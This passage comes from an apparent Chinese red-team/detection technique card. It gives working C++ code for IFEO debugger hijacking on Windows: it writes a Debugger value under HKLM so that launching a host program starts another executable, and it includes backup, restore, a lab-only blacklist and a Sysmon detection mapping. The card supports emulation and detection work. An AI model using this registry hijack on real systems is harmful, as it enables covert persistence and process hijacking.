                                reinterpret_cast<const BYTE*>(value.c_str()), bytes);
    if (st == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "registry write denied");
    if (st != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegSetValueExW failed: " + winErr(static_cast<DWORD>(st)));
}
// setDwordValue：写入 REG_DWORD 值，供 UseFilter=1 使用
void setDwordValue(HKEY h, const wchar_t* name, DWORD value) {
    LSTATUS st = RegSetValueExW(h, name, 0, REG_DWORD,
                                reinterpret_cast<const BYTE*>(&value), sizeof(value));
    if (st == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "registry write denied");
    if (st != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegSetValueExW failed: " + winErr(static_cast<DWORD>(st)));
}
```

条件：见卡头前提；读写均使用 `HKEY_LOCAL_MACHINE` 的原生 64 位视图，调用方须保证映像名为合法 basename；`readStringValue` 只接受 `REG_SZ`/`REG_EXPAND_SZ`，其他类型按 `E_VERIFY` 拒绝。
检测/噪声：`RegOpenKeyExW`/`RegQueryValueExW` 为只读查询，不产生事件；`RegCreateKeyExW`/`RegSetValueExW` 对应 Sysmon 12（创建子键）与 13（注册表值设置）观测面，写入后待本工具日志与回读校验确认。

### 8. 注册表删除、备份目录与系统 reg.exe 调用

本段实现恢复链所需的删除与外部工具调用：`deleteValueIfExists` 删除指定值，`deleteKeyIfEmpty` 仅在子键无子键且无值时删除，`ensureParentDirs` 逐级创建备份父目录，`runRegTool` 以 System32 下 `reg.exe` 绝对路径执行 `export`/`import`/`delete` 并等待退出，`writeAbsentMarkerReg` 在原键不存在时写入 UTF-16LE 的 `[-HKLM\...]` 标记 `.reg`。

```cpp
// IFEO调试器劫持.cpp 第 8/12 段：注册表删除、备份目录与系统 reg.exe 调用
// deleteValueIfExists：删除指定值；值不存在或键不存在返回 false，其他错误按退出码抛出
bool deleteValueIfExists(const std::wstring& subkey, const wchar_t* name) {
    HKEY h = nullptr;
    LSTATUS st = RegOpenKeyExW(HKEY_LOCAL_MACHINE, subkey.c_str(), 0, KEY_SET_VALUE, &h);
    if (st == ERROR_FILE_NOT_FOUND || st == ERROR_PATH_NOT_FOUND) return false;
    if (st == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "registry write denied");
    if (st != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegOpenKeyExW failed: " + winErr(static_cast<DWORD>(st)));
    st = RegDeleteValueW(h, name);
    RegCloseKey(h);
    if (st == ERROR_FILE_NOT_FOUND) return false;
    if (st == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "registry delete denied");
    if (st != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegDeleteValueW failed: " + winErr(static_cast<DWORD>(st)));
    return true;
}
// deleteKeyIfEmpty：只有子键无子键且无值时删除该子键；有残留值时不删，返回 false
bool deleteKeyIfEmpty(const std::wstring& subkey) {
    HKEY h = nullptr;
    LSTATUS st = RegOpenKeyExW(HKEY_LOCAL_MACHINE, subkey.c_str(), 0, KEY_READ, &h);
    if (st == ERROR_FILE_NOT_FOUND || st == ERROR_PATH_NOT_FOUND) return false;
    if (st == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "registry read denied");
    if (st != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegOpenKeyExW failed: " + winErr(static_cast<DWORD>(st)));
    DWORD subKeys = 0, values = 0;
    st = RegQueryInfoKeyW(h, nullptr, nullptr, nullptr, &subKeys, nullptr, nullptr,
                          &values, nullptr, nullptr, nullptr, nullptr);
    RegCloseKey(h);
    if (st != ERROR_SUCCESS)
        throw CardError(2, "E_INTERNAL", "RegQueryInfoKeyW failed: " + winErr(static_cast<DWORD>(st)));
    // 子键下还有其它值或子键时保留，避免误删宿主原有配置
    if (subKeys != 0 || values != 0) return false;
    st = RegDeleteKeyW(HKEY_LOCAL_MACHINE, subkey.c_str());
    if (st == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "registry delete denied");
    if (st != ERROR_SUCCESS && st != ERROR_FILE_NOT_FOUND)
        throw CardError(2, "E_INTERNAL", "RegDeleteKeyW failed: " + winErr(static_cast<DWORD>(st)));
    return st == ERROR_SUCCESS;
}
// ensureParentDirs：逐级创建文件所在父目录；已存在视为成功，失败返回 false
bool ensureParentDirs(const std::wstring& filePath) {
    size_t pos = filePath.find_last_of(L"\\/");
    if (pos == std::wstring::npos) return true;
    std::wstring dir = filePath.substr(0, pos);
    if (dir.size() == 2 && dir[1] == L':') return true;  // 盘符根目录已存在
    for (size_t i = 1; i < dir.size(); ++i) {
        if (dir[i] == L'\\' || dir[i] == L'/') {
            std::wstring part = dir.substr(0, i);
            if (part.size() == 2 && part[1] == L':') continue;  // 跳过盘符段
            if (!CreateDirectoryW(part.c_str(), nullptr)) {
                DWORD e = GetLastError();
                if (e != ERROR_ALREADY_EXISTS) return false;
            }
        }
    }
    if (!CreateDirectoryW(dir.c_str(), nullptr)) {
        DWORD e = GetLastError();
        if (e != ERROR_ALREADY_EXISTS) return false;
    }
    return true;
}
// runRegTool：以 System32 下的绝对路径 reg.exe 执行参数并等待退出；返回 reg.exe 退出码
// 失败分支：定位/启动失败 E_INTERNAL(2)，等待超过 15 秒终止子进程并报 E_TIMEOUT(2)
DWORD runRegTool(const std::wstring& args) {
    wchar_t sys[MAX_PATH] = {};
    if (!GetSystemDirectoryW(sys, MAX_PATH))
        throw CardError(2, "E_INTERNAL", "GetSystemDirectoryW failed");
    std::wstring regPath = std::wstring(sys) + L"\\reg.exe";
    if (!regularFileExistsW(regPath))
        throw CardError(2, "E_INTERNAL", "system reg.exe not found");
    std::wstring cmd = L"\"" + regPath + L"\" " + args;
    std::vector<wchar_t> cmdBuf(cmd.begin(), cmd.end());
    cmdBuf.push_back(L'\0');
    // 隐藏窗口且不继承控制台，CreateProcessW 直接启动，不经过 shell
    STARTUPINFOW si{}; si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};
    if (!CreateProcessW(regPath.c_str(), cmdBuf.data(), nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        DWORD e = GetLastError();
        throw CardError(2, "E_INTERNAL", "failed to start reg.exe: " + winErr(e));
    }
    DWORD wr = WaitForSingleObject(pi.hProcess, 15000);
    if (wr != WAIT_OBJECT_0) {
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        throw CardError(2, "E_TIMEOUT", "reg.exe timed out");
    }
    DWORD code = 0;
    GetExitCodeProcess(pi.hProcess, &code);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    return code;
}
// writeAbsentMarkerReg：键原本不存在时写 UTF-16LE .reg 标记 [-HKLM\...]，
// 使恢复阶段统一 reg import 时可删除整个自建子键（reg import 对已存在键是合并而非替换）
void writeAbsentMarkerReg(const std::wstring& path, const std::wstring& imageW) {
    if (!ensureParentDirs(path))
        throw CardError(2, "E_INTERNAL", "cannot create backup directory");
    std::wstring text = L"Windows Registry Editor Version 5.00\r\n\r\n[-HKLM\\" +
                        regKeyForImage(imageW) + L"]\r\n";
    std::vector<BYTE> bytes;
    bytes.push_back(0xFF); bytes.push_back(0xFE);  // UTF-16LE BOM
    const BYTE* raw = reinterpret_cast<const BYTE*>(text.data());
    bytes.insert(bytes.end(), raw, raw + text.size() * sizeof(wchar_t));
    HANDLE h = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "cannot write backup marker: " + winErr(e));
    }
    DWORD written = 0;
    BOOL ok = WriteFile(h, bytes.data(), static_cast<DWORD>(bytes.size()), &written, nullptr);
    DWORD e = ok ? 0 : GetLastError();
    CloseHandle(h);
    if (!ok || static_cast<size_t>(written) != bytes.size())
        throw CardError(2, "E_INTERNAL", "backup marker write failed: " + winErr(e));
}
```

条件：见卡头前提；`runRegTool` 只调用 `System32\reg.exe` 且不经过 shell，参数由调用方以引号拼接；`writeAbsentMarkerReg` 与 `ensureParentDirs` 在隔离靶场临时目录创建备份目录与 `.reg` 文件，结束按清理步骤删除。
检测/噪声：`reg.exe export/import/delete` 作为独立进程启动（Sysmon 1 可见 `reg.exe` 命令行，`reg import` 若执行则伴随注册表写入）；`deleteValueIfExists`/`deleteKeyIfEmpty` 触发 `RegDeleteValueW`/`RegDeleteKeyW`（Sysmon 12/13/14 的删除事件观测面）；`writeAbsentMarkerReg` 产生本地文件创建（Sysmon 11 观测面）。

### 9. 启动宿主演示与只读自检

本段实现 `launchHost` 与 `selftest`：前者以 `CreateProcessW` 启动自备宿主，系统在 IFEO 生效时改为创建调试器进程并把原宿主路径附在命令行，工具等待最多 5 秒记录调试器是否退出；后者只读检查管理员令牌、IFEO 子键与 `Debugger` 值、备份文件状态，向 `stdout` 输出 `writes=0` 摘要，不写注册表也不启动进程。

```cpp
// IFEO调试器劫持.cpp 第 9/12 段：启动宿主演示与只读自检
// launchHost：以 CreateProcessW 启动自备宿主；存在 IFEO Debugger 时系统改为拉起调试器
// 调试器进程的命令行附带原宿主路径；等待 5 秒仅用于演示调试器退出，超时不视为失败
void launchHost(const Config& cfg) {
    emitLog(1, "INFO", "launch.begin", 0, "CreateProcessW host: " + cfg.hostImage);
    std::wstring cmd = L"\"" + cfg.hostFullPathW + L"\"";
    std::vector<wchar_t> cmdBuf(cmd.begin(), cmd.end());
    cmdBuf.push_back(L'\0');
    STARTUPINFOW si{}; si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};
    if (!CreateProcessW(cfg.hostFullPathW.c_str(), cmdBuf.data(), nullptr, nullptr, FALSE,
                        0, nullptr, nullptr, &si, &pi)) {
        DWORD e = GetLastError();
        // 调试器不存在时也可能返回 ERROR_FILE_NOT_FOUND；权限拒绝归 E_PERM(4)
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "CreateProcessW(host) failed: " + winErr(e));
    }
    // 返回的进程句柄对应系统实际启动的调试器进程；等待用于演示调试器输出
    DWORD wr = WaitForSingleObject(pi.hProcess, 5000);
    DWORD exitCode = 0;
    if (wr == WAIT_OBJECT_0) GetExitCodeProcess(pi.hProcess, &exitCode);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    // 仅记录可迁移描述，不写 PID、主机名与绝对路径；超时表示调试器仍在运行
    std::string msg = wr == WAIT_OBJECT_0
        ? std::string("host launch returned: debugger process exited, exit_code=") +
              std::to_string(exitCode)
        : std::string("host launch returned: debugger process still running");
    emitLog(1, "INFO", "launch.ok", 0, msg);
}
// selftest：只读检查配置、管理员令牌、IFEO 键状态与备份文件，不写注册表、不启动进程
int selftest(const Config& cfg) {
    emitLog(1, "INFO", "selftest.begin", 0, "read-only IFEO check");
    bool elev = isElevated();
    // 管理员令牌只读检查不影响退出码；apply/restore 才强制要求提权
    emitLog(1, "INFO", "admin.check", 0, std::string("admin=") + (elev ? "elevated" : "not-elevated"));
    if (!elev)
        emitLog(2, "WARN", "admin.check", 0, "not elevated: apply/restore will fail with E_PERM");
    std::wstring subkey = regKeyForImage(cfg.hostImageW);
    bool keyPresent = keyExists(subkey);
    std::wstring dbgVal; bool debuggerPresent = false;
    readStringValue(subkey, L"Debugger", dbgVal, debuggerPresent);
    bool backupPresent = regularFileExistsW(cfg.backupFullPathW);
    // 日志只记映像名与 0/1 状态，不打印 Debugger 值或备份文件内容
    emitLog(1, "INFO", "registry.state", 0,
            "image=" + cfg.hostImage + " key_exists=" + (keyPresent ? "1" : "0") +
            " debugger_present=" + (debuggerPresent ? "1" : "0") +
            " backup_file=" + (backupPresent ? "1" : "0"));
    // stdout 摘要便于人工与脚本核对，明确标注 writes=0
    std::printf("selftest ok: image=%s key_exists=%d debugger_present=%d backup_file=%d admin=%d writes=0\n",
                cfg.hostImage.c_str(), keyPresent ? 1 : 0, debuggerPresent ? 1 : 0,
                backupPresent ? 1 : 0, elev ? 1 : 0);
    emitLog(1, "INFO", "selftest.ok", 0, "read-only selftest passed; no registry writes");
    return 0;
}
```

条件：见卡头前提；`launchHost` 仅在 `--apply` 且未指定 `--no-launch` 时调用，宿主须已通过文件存在与黑名单校验；`selftest` 只读查询注册表与文件，普通权限即可运行（读取 HKLM 一般允许），不要求提权。
检测/噪声：`launchHost` 的 `CreateProcessW` 是本卡唯一的自发进程创建点（Sysmon 1 的父进程为工具自身；IFEO 生效时实际起点是调试器进程，命令行含原宿主路径）；`selftest` 仅只读查询，不产生注册表写入或进程创建事件。

### 10. 备份、写入 Debugger/可选过滤值并启动宿主

本段实现 `applyIfeo`：要求管理员令牌，拒绝覆盖已有 `Debugger` 值；原键存在时用 `reg export` 导出备份并核对非空，原键不存在时写删除标记 `.reg`；随后创建子键写入 `Debugger`（及 `--use-filter` 时的 `UseFilter=1`/`FilterFullPath`），回读校验后默认启动宿主，否则记 `launch.skipped`。

```cpp
// IFEO调试器劫持.cpp 第 10/12 段：备份、写入 Debugger/可选过滤值并启动宿主
// applyIfeo：要求管理员令牌；拒绝覆盖已有 Debugger；键存在时 reg export 备份，
// 键不存在时写 [-HKLM\...] 标记；写值后回读校验，最后按需启动宿主
int applyIfeo(const Config& cfg) {
    if (!isElevated())
        throw CardError(4, "E_PERM", "administrator token required for HKLM write");
    emitLog(1, "INFO", "apply.begin", 0, "IFEO apply starting: " + cfg.hostImage);
    std::wstring subkey = regKeyForImage(cfg.hostImageW);
    // 先检查原状态：已有 Debugger 值说明可能已有劫持或上次未恢复，拒绝覆盖
    std::wstring existing; bool dbgPresent = false;
    readStringValue(subkey, L"Debugger", existing, dbgPresent);
    if (dbgPresent)
        throw CardError(3, "E_VERIFY", "Debugger value already present; run --restore first");
    // 备份原状态：键存在走 reg export 原样导出；键不存在写删除标记供恢复导入
    bool keyWasPresent = keyExists(subkey);
    if (keyWasPresent) {
        if (!ensureParentDirs(cfg.backupFullPathW))
            throw CardError(2, "E_INTERNAL", "cannot create backup directory");
        if (regularFileExistsW(cfg.backupFullPathW))
            emitLog(2, "WARN", "backup.overwrite", 0, "existing backup file will be overwritten");
        std::wstring args = L"export \"" + regDisplayPath(cfg.hostImageW) +
                            L"\" \"" + cfg.backupFullPathW + L"\" /y";
        emitLog(1, "INFO", "backup.begin", 0, "exporting existing IFEO key: " + cfg.hostImage);
        DWORD rc = runRegTool(args);
        if (rc != 0)
            throw CardError(2, "E_INTERNAL", "reg export failed with exit code " + std::to_string(rc));
        // 核对备份文件存在且非空，避免恢复阶段拿不到原状态
        long long sz = fileSizeW(cfg.backupFullPathW);
        if (!regularFileExistsW(cfg.backupFullPathW) || sz <= 0)
            throw CardError(3, "E_VERIFY", "backup file missing or empty after reg export");
        emitLog(1, "INFO", "backup.ok", 0, "existing IFEO key exported to backup",
                nullptr, sz);
    } else {
        writeAbsentMarkerReg(cfg.backupFullPathW, cfg.hostImageW);
        emitLog(1, "INFO", "backup.absent_marker", 0,
                "target key absent; wrote delete marker for restore", nullptr,
                fileSizeW(cfg.backupFullPathW));
    }
    // 创建/打开 IFEO 子键并写 Debugger 为解析后的绝对路径（源码无硬编码系统路径）
    HKEY h = createKeyForWrite(subkey);
    try {
        setStringValue(h, L"Debugger", cfg.debuggerFullPathW);
        emitLog(1, "INFO", "reg.write.ok", 0, "Debugger value written for " + cfg.hostImage);
        // 可选 UseFilter=1 + FilterFullPath：只在宿主全路径匹配时启用调试器替换
        if (cfg.useFilter) {
            setDwordValue(h, L"UseFilter", 1);
            setStringValue(h, L"FilterFullPath", cfg.filterFullPathW);
            emitLog(1, "INFO", "filter.write", 0, "UseFilter=1 and FilterFullPath written");
        }
        RegCloseKey(h);
    } catch (...) {
        // 写值中途失败先关闭句柄，交由上层提示 --restore 回滚
        RegCloseKey(h);
        throw;
    }
    // 回读校验写入结果与配置一致，防止权限或视图错位导致静默失败
    std::wstring readback; bool readOk = false;
    readStringValue(subkey, L"Debugger", readback, readOk);
    if (!readOk || _wcsicmp(readback.c_str(), cfg.debuggerFullPathW.c_str()) != 0)
        throw CardError(3, "E_VERIFY", "Debugger readback mismatch after write");
    emitLog(1, "INFO", "reg.verify.ok", 0, "Debugger value verified");
    // 默认用 CreateProcessW 启动宿主触发机制；--no-launch 仅写值便于手工触发或采集
    if (!cfg.noLaunch) launchHost(cfg);
    else emitLog(1, "INFO", "launch.skipped", 0, "--no-launch set; host not started");
    emitLog(1, "INFO", "apply.ok", 0, "IFEO apply completed; run --restore before cleanup");
    return 0;
}
```

条件：见卡头前提；仅自备隔离测试机、管理员令牌执行；原键存在时 `<BACKUP_REG>` 被 `/y` 覆盖（记 `backup.overwrite` WARN），原键不存在时写入删除标记；写值后若回读不一致退出 3，若中途失败须手动 `--restore`。
检测/噪声：`reg.exe export` 启动独立进程（Sysmon 1 可见 `reg.exe` 命令行）；`RegCreateKeyExW` 对应 Sysmon 12（新建 IFEO 子键）、`RegSetValueExW` 对应 Sysmon 13（`Debugger`，以及 `UseFilter`/`FilterFullPath` 各自的值设置事件）；随后 `CreateProcessW` 宿主触发 Sysmon 1 中调试器进程创建与 Sysmon 7 调试器模块加载。

### 11. 导入备份或直接删除值并核对已恢复

本段实现 `restoreIfeo`：要求管理员令牌；备份文件存在时 `reg import` 导入恢复，备份缺失时记 WARN 走直接删除分支；随后无论是否导入都删除本工具新增的 `Debugger`（走 `reg delete ... /v Debugger /f`）与 `UseFilter`/`FilterFullPath`，在子键为空时删除子键，最后回读确认 `Debugger` 不存在。

```cpp
// IFEO调试器劫持.cpp 第 11/12 段：导入备份或直接删除值并核对已恢复
// restoreIfeo：要求管理员令牌；备份存在时 reg import 恢复原键，随后删除本工具新增的
// Debugger/UseFilter/FilterFullPath（reg import 是合并，不会删除新增值）；
// 备份缺失时走 reg delete /v Debugger /f 与直接删除值，最后核对 Debugger 不存在
int restoreIfeo(const Config& cfg) {
    if (!isElevated())
        throw CardError(4, "E_PERM", "administrator token required for HKLM restore");
    std::wstring subkey = regKeyForImage(cfg.hostImageW);
    emitLog(1, "INFO", "restore.begin", 0, "IFEO restore starting: " + cfg.hostImage);
    // 有备份则按调用链 reg import 恢复；导入标记 [-HKLM\...] 会删除整个自建子键
    if (regularFileExistsW(cfg.backupFullPathW)) {
        long long sz = fileSizeW(cfg.backupFullPathW);
        if (sz <= 0) throw CardError(3, "E_VERIFY", "backup file is empty");
        std::wstring args = L"import \"" + cfg.backupFullPathW + L"\"";
        DWORD rc = runRegTool(args);
        if (rc != 0)
            throw CardError(2, "E_INTERNAL", "reg import failed with exit code " + std::to_string(rc));
        emitLog(1, "INFO", "restore.import.ok", 0, "backup imported: " + cfg.hostImage);
    } else {
        emitLog(2, "WARN", "restore.no_backup", 0, "backup file absent; deleting values directly");
    }
    // 无论是否导入备份，都清理 apply 新增值；reg import 对已存在键是合并而非替换
    std::wstring dummy; bool dbgPresent = false;
    readStringValue(subkey, L"Debugger", dummy, dbgPresent);
    if (dbgPresent) {
        // 原键存在但无 Debugger 或备份缺失时，按调用链 reg delete /v Debugger /f 删除
        std::wstring args = L"delete \"" + regDisplayPath(cfg.hostImageW) +
                            L"\" /v Debugger /f";
        DWORD rc = runRegTool(args);
        if (rc != 0)
            throw CardError(2, "E_INTERNAL", "reg delete Debugger failed with exit code " +
                            std::to_string(rc));
        emitLog(1, "INFO", "restore.delete.ok", 0, "Debugger value deleted via reg delete");
    } else {
        emitLog(1, "INFO", "restore.delete.skipped", 0, "Debugger value already absent");
    }
    // 清理 UseFilter 与 FilterFullPath；它们不是原键必备值，直接按值删除
    bool filterRemoved = false;
    if (deleteValueIfExists(subkey, L"UseFilter")) filterRemoved = true;
    if (deleteValueIfExists(subkey, L"FilterFullPath")) filterRemoved = true;
    if (filterRemoved)
        emitLog(1, "INFO", "restore.filter.cleaned", 0, "UseFilter/FilterFullPath removed");
    // 若子键已为空则删除，保留仍有其它值的原有键（例如宿主原有配置）
    if (deleteKeyIfEmpty(subkey))
        emitLog(1, "INFO", "restore.key.deleted", 0, "empty IFEO subkey removed");
    // 复验：Debugger 值必须不存在，否则按校验失败退出 3
    readStringValue(subkey, L"Debugger", dummy, dbgPresent);
    if (dbgPresent)
        throw CardError(3, "E_VERIFY", "Debugger value still present after restore");
    emitLog(1, "INFO", "restore.verify.ok", 0, "IFEO restore verified: Debugger absent");
    return 0;
}
```

条件：见卡头前提；仅对已通过黑名单与路径校验的自备宿主执行；备份文件存在时导入前核对非空，缺失时直接删除并记 WARN；若 `reg delete`/`reg import` 非零退出按 `E_INTERNAL` 退出，复验仍存在 `Debugger` 按 `E_VERIFY` 退出。
检测/噪声：`reg.exe import` 与 `reg delete` 启动独立进程并产生注册表写入/删除（Sysmon 1 的 `reg.exe` 命令行，Sysmon 12/13/14 的 IFEO 子键变更）；`RegDeleteValueW`/`RegDeleteKeyW` 直接删除过滤值与空子键；`restore.verify.ok` 前伴随只读回读。

### 12. 主流程编排与异常兜底

本段实现 `run` 与 `main`：`run` 强制 x64 构建（32 位进程访问 WOW6432Node 视图，与 64 位宿主不一致），解析命令行与四层配置，调用 `prepareConfig` 校验路径后按模式分发到 `applyIfeo`/`restoreIfeo`/`selftest`；`main` 分层捕获 `CardError`、标准异常与未知异常，写 `fatal` 日志并返回 D02 退出码 0–4。失败后不自动回滚，由调用方按收尾步骤恢复。

```cpp
// IFEO调试器劫持.cpp 第 12/12 段：主流程编排与异常兜底
// 流程说明：失败阶段不自动回滚，避免异常路径继续写注册表；
// --apply 中途失败时由调用方按收尾步骤执行 --restore 或 reg import <BACKUP_REG>。
// run：要求 x64 构建，解析命令行与配置，校验路径后按模式分发到 selftest/apply/restore
int run(int argc, char** argv) {
#ifndef _WIN64
    // 32 位进程访问的是 WOW6432Node 视图，与 64 位宿主的 IFEO 子键不一致
    throw CardError(3, "E_VERIFY", "x64 build required (IFEO key is in native 64-bit view)");
#endif
    Options o = parseArgs(argc, argv);
    Config cfg = loadConfig(o);
    // apply 要求宿主与调试器文件存在；selftest 只读提示缺失；restore 仅需映像名与备份
    prepareConfig(cfg, cfg.apply);
    if (cfg.apply) return applyIfeo(cfg);
    if (cfg.restore) return restoreIfeo(cfg);
    return selftest(cfg);
}
}  // namespace
// main：程序入口；分层捕获 CardError、std::exception 与未知异常，输出 fatal 日志并返回 0–4
int main(int argc, char** argv) {
    try { return run(argc, argv); }
    catch (const CardError& e) {
        // 受控错误透传自带退出码与「短码: 详情」到 fatal 日志
        emitLog(3, "ERROR", "fatal", e.code, "aborted",
                (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {
        // 未预期标准异常按 E_INTERNAL(2) 兜底
        emitLog(3, "ERROR", "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        // 未知异常不泄漏内容，同样按 E_INTERNAL(2) 兜底
        emitLog(3, "ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```

条件：见卡头前提；`--apply` 需要管理员令牌且宿主/调试器文件存在；`--restore` 需要管理员令牌；无模式时默认 `--selftest` 只读；非 x64 构建直接退出 3。
检测/噪声：成功路径只产生配置读取、`reg.exe` 子进程、注册表写入/删除与一次宿主启动（`--apply`）；`fatal` 日志按 `CardError` 的 code/shortCode 或 C++ 异常分类输出 rc=0–4，不写配置原文、凭据或绝对地址。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法与安全边界，不读配置、不访问注册表 | 0 | `E_OK` |
| `--selftest`（或默认无模式） | 只读检查管理员令牌、IFEO 子键与 `Debugger` 值、备份文件状态，`stdout` 输出 `selftest ok: ... writes=0`；不写注册表、不启动进程 | 0 | `E_OK`（`admin.check`/`registry.state`/`selftest.ok`）；非提权仅 WARN |
| `--apply` 正常流程 | 拒绝已有 `Debugger` → 键存在则 `reg export` 备份并核对非空（键不存在则写 `[-HKLM\...]` 标记）→ 写 `Debugger`（及可选 `UseFilter=1`/`FilterFullPath`）→ 回读一致 → `CreateProcessW` 启动宿主（或 `--no-launch` 跳过） | 0 | `E_OK`（`backup.ok` 或 `backup.absent_marker`、`reg.write.ok`、`reg.verify.ok`、`launch.ok`、`apply.ok`） |
| 非管理员令牌执行 `--apply`/`--restore`，或注册表 API 返回 `ERROR_ACCESS_DENIED` | 在写入前以 `E_PERM` 拒绝；若在写入中途被拒则关闭句柄并退出，等待调用方 `--restore` | 4 | `E_PERM`（`fatal`） |
| 已有 `Debugger` 值、`Debugger` 回读不一致、`apply` 时宿主/调试器文件缺失、`reg export` 后备份缺失或为空、`restore` 后仍存在 `Debugger` | 按校验失败退出；已写入的值需执行 `--restore` 或 `reg import <BACKUP_REG>` 回滚 | 3 | `E_VERIFY`（`fatal`） |
| `Debugger` 配置为裸文件名（如 `demo-debugger.exe`） | `prepareConfig` 在访问注册表前拒绝，提示 Windows 会按系统目录解析 | 1 | `E_ARG`（`fatal`） |
| 宿主或调试器映像名在系统/辅助功能黑名单内，或宿主位于 Windows 目录，或扩展名非 `.exe` | 在访问注册表前拒绝，不创建子键、不写值 | 1 | `E_ARG`（`fatal`） |
| `reg.exe` 找不到、启动失败、退出码非 0 或 15 秒超时 | 超时先终止 `reg.exe`；非零退出码或失败按 `E_INTERNAL`/`E_TIMEOUT` 退出，不继续后续步骤 | 2 | `E_INTERNAL` / `E_TIMEOUT`（`fatal`） |
| `--restore` 备份缺失 | 记 `restore.no_backup` WARN，走 `reg delete ... /v Debugger /f` 与直接删除过滤值/空子键，最后复验 `Debugger` 不存在 | 0 或 3 | `E_OK`；复验失败为 `E_VERIFY` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容 | 文件层拒绝，不进入校验与注册表操作 | 3 | `E_JSON`（`fatal`） |
| 已知 JSON 字段非字符串 | 合并在类型检查处拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 未知参数、缺值、模式冲突、`--use-filter`/`--no-launch` 未配 `--apply`、`log_level` 非枚举、路径超长、显式配置不存在 | 参数/配置校验失败 | 1 | `E_ARG`（`fatal`） |
| 非 x64 构建 | `run` 入口拒绝，避免写入错误注册表视图 | 3 | `E_VERIFY`（`fatal`） |

## 对应检测观测

以下观测点按库内 [Windows启动链全景检测映射](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/检测映射.md) 第 2.1 节、[Windows冷门启动点.md](../../../../../知识库/检测响应/持久化与启动链/命令卡/Windows冷门启动点.md)、[Sysmon IFEO 注册表规则](../../../../../知识库/检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_image_file_exec_options.xml) 与 [debugging-a-service.md](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/上游原文/MicrosoftDocs-win32/desktop-src/Services/debugging-a-service.md) 整理；本卡只做文档核对，未在实机采集事件，事件号与字段名以目标 Windows 版本的 Sysmon manifest 为准，具体规则名与阈值**写卡时回填**。

- **Sysmon 13（RegistryValueSet）**：`TargetObject` 以 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\` 开头，包含 `\<HOST_EXE>\Debugger`、`\<HOST_EXE>\UseFilter`（`REG_DWORD` 值 `1`）与 `\<HOST_EXE>\FilterFullPath` 的设置事件；`Details`/`EventData` 体现 `Debugger = <DEBUGGER_EXE>` 绝对路径。库内 olafhartong 模块化配置的 `include_image_file_exec_options.xml` 第 5–6 行以 `begin with` 同时包含原生与 `Wow6432Node` 两条 IFEO 路径并标注 `technique_id=T1546.012`，可直接作为采集依据；本卡只写原生 64 位视图，因此观测上只应出现原生路径事件（若出现 `Wow6432Node` 写入则是其他行为）。
- **Sysmon 12（RegistryCreateDelete）**：`\<HOST_EXE>` 子键原本不存在时，`RegCreateKeyExW` 产生子键创建事件；`--restore` 导入标记 `[-HKLM\...]` 或删除空子键时产生删除事件（具体事件号依 Sysmon 版本，12 覆盖创建/删除键，13 覆盖值设置，14 覆盖值删除/重命名；本卡以 12/13 为主线）。
- **Sysmon 1（ProcessCreate）**：最直接的机制线索是 `Image` 为 `<DEBUGGER_EXE>` 的绝对路径、`CommandLine` 含原宿主路径（`<HOST_EXE>` 完整路径或映像名，随系统版本与启动方式而变），`ParentImage` 为触发者（可能是本工具 `IFEO调试器劫持.exe`、`explorer.exe` 或手工执行命令的 shell）；正常情况下不会看到宿主进程本身以原映像启动，或由调试器再拉起宿主时出现父子关系 `<DEBUGGER_EXE> -> <HOST_EXE>`。若只看到 `reg.exe export/import/delete` 进程则说明处于备份/恢复阶段；需与 IFEO 写入事件按时间戳关联。
- **Sysmon 7（ImageLoad）**：`Image` 为 `<DEBUGGER_EXE>` 进程时加载的模块（`ImageLoaded`、`Signed`、`Hashes`）；若自备调试器再以 `CreateProcessW` 拉起原宿主，宿主进程的模块加载也可作为链路佐证。本工具自身仅加载系统 DLL，不加载自备调试器代码。
